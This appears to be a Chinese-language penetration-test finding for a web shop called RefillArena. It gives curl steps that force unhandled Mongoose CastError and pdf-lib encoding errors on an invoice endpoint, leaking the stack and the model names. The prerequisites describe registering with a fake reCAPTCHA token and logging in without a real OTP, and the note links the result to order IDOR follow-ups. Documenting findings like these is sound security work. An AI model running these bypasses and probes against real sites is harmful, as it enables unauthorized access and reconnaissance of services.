# RefillArena 发票接口未包装异常回显：Mongoose CastError + pdf-lib WinAnsi 指纹

> 环境占位：`B=https://<target>`。Next.js + NextAuth + MongoDB(Mongoose)，发票由 pdf-lib 在服务端生成。

## 一、前置条件

1. **任意一个自助注册账号**（零成本）：
   - `POST /api/register`，`recaptchaToken` 传任意 `03AGdBq2...` 形态假值即可建号（kb#835）；
   - `GET /api/auth/csrf` → `POST /api/auth/callback/credentials`，**省略 otp 或传任意 6 位**即可拿到会话（kb#996）；cookie 带 `__Secure-` 前缀，必须 https + cookie jar。
2. `curl --noproxy '*'` 直连（代理会改写 500 错误体，直接造成漏判）。
3. 若要触发 WinAnsi 分支，需要一笔**自有**订单，其 `cartItems[].productValue` 含非 WinAnsi 字符（中文 / NUL / emoji）——下单时该字段由客户端提供。

## 二、复现步骤

### 1) 主判据：非法 order key → Mongoose CastError

```bash
B=https://<target>; JAR=/tmp/jar.txt
# 0) 注册 + 登录拿会话（略，见上文前置）
# 1) 8 位 hex（非 24 位 ObjectId）
curl -sS --noproxy '*' -b $JAR -o /tmp/r1.body -w '%{http_code} %{size_download}\n' \
  "$B/api/orders/A10FCD0F/invoice"
# 期望 500：
# {"error":"Cast to ObjectId failed for value \"A10FCD0F\" (type string) at path \"_id\" for model \"Orders\""}

curl -sS --noproxy '*' -b $JAR -o /tmp/r2.body -w '%{http_code} %{size_download}\n' \
  "$B/api/orders/DEADBEEF/invoice"
# 同样 500，文案仅换 value
```

### 2) 阴性对照（必须同轮）

```bash
# a) 匿名：应 401 —— 证明鉴权先于查询，缺陷仅对登录用户开放
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$B/api/orders/A10FCD0F/invoice"

# b) 自有真实订单的 24 位 hex ObjectId：应 200 application/pdf
curl -sS --noproxy '*' -b $JAR -D - -o /tmp/inv.pdf "$B/api/orders/<24位hex>/invoice"
```

### 3) 第二判据：pdf-lib WinAnsi 编码异常

```bash
# 先用自有会话建一笔 productValue 含非 WinAnsi 字符的订单（如 "日本語_9c1" 或含 \u0000）
curl -sS --noproxy '*' -b $JAR -o /tmp/o.json -w '%{http_code}\n' \
  -X POST "$B/api/orders/nowpayments" -H 'Content-Type: application/json' \
  --data '{"email":"<自有邮箱>","cartItems":[{"productId":"<真实24位hex>","productValue":"日本語_9c1","productQuantity":1,"productType":"fixed"}]}'
# 取 order_id 后再取 invoice：
curl -sS --noproxy '*' -b $JAR -o /tmp/r3.body -w '%{http_code}\n' \
  "$B/api/orders/<order_id>/invoice"
# 期望 500：{"error":"WinAnsi cannot encode \"日\" (0x65e5)"}

# 4) PDF 元数据指纹（正常订单）
strings /tmp/inv.pdf | head -50   # 或 python 解 /Producer（UTF-16BE）
# 期望：pdf-lib (https://github.com/Hopding/pdf-lib)
```

## 三、判据速记

| 观察 | 含义 |
|---|---|
| 登录用户 + 非 ObjectId key → 500 CastError 原文 | Mongoose 异常未包装直出，泄露 ODM 与模型名 `Orders` |
| 匿名同请求 → 401 | 鉴权在查询之前，缺陷面=任意登录用户（自助注册即可） |
| 24 位 hex 自有订单 → 200 `application/pdf` | 正常路径可用，500 不是路由不存在 |
| productValue 含中文/NUL → 500 `WinAnsi cannot encode` | pdf-lib 编码异常未处理，泄露 PDF 库 |
| PDF `/Producer` = `pdf-lib (...)` | 客户端侧独立佐证库指纹 |

## 四、失败常见原因

1. **拿匿名会话去打** → 恒 401，看不到 CastError。必须带登录态。
2. **用了 24 位合法 ObjectId** → 200 正常出 PDF，不报错；触发点是**长度/字符不合法**（8 位 hex、DEADBEEF 等），不是「不存在的订单」。
3. **不是自有订单** → 24 位 ObjectId 会走归属校验返回其它状态；要观察正常 PDF 必须用自己创建的订单。
4. **productValue 用普通 ASCII** → 不会触发 WinAnsi；必须是中文/emoji/NUL 等超出 WinAnsi 字符集的字符（且该值在订单落库时未被过滤）。
5. **走了本机代理** → 500 常见被改写成 502/000；全程 `--noproxy '*'`。
6. **登录链踩 otp 坑** → 部分构建要求 otp 字段存在；传空串或任意 6 位即可（服务端从未强制，见 kb#996）。

## 五、影响与边界

- 泄露：Mongoose ODM 存在性 + 模型名 `Orders`、pdf-lib 版本指纹、字段级校验缺失（`_id` 直接受客户端字符串）。
- 未验证到：错误体里没有堆栈路径/更细的表结构；不属于可直接读写他人订单的越权（那部分是 kb#848 / kb#959）。
- 可用于：技术栈精确画像、后续针对 Mongoose/pdf-lib 的版本级测试定位、确认「输入未做 ObjectId 类型校验」这一实现缺陷。
- 关联：kb#835（伪造 recaptchaToken 注册）、kb#996（otp 第二因子不生效）、kb#848（订单 IDOR）、kb#184/kb#898（同类「框架异常裸直出」方法论）。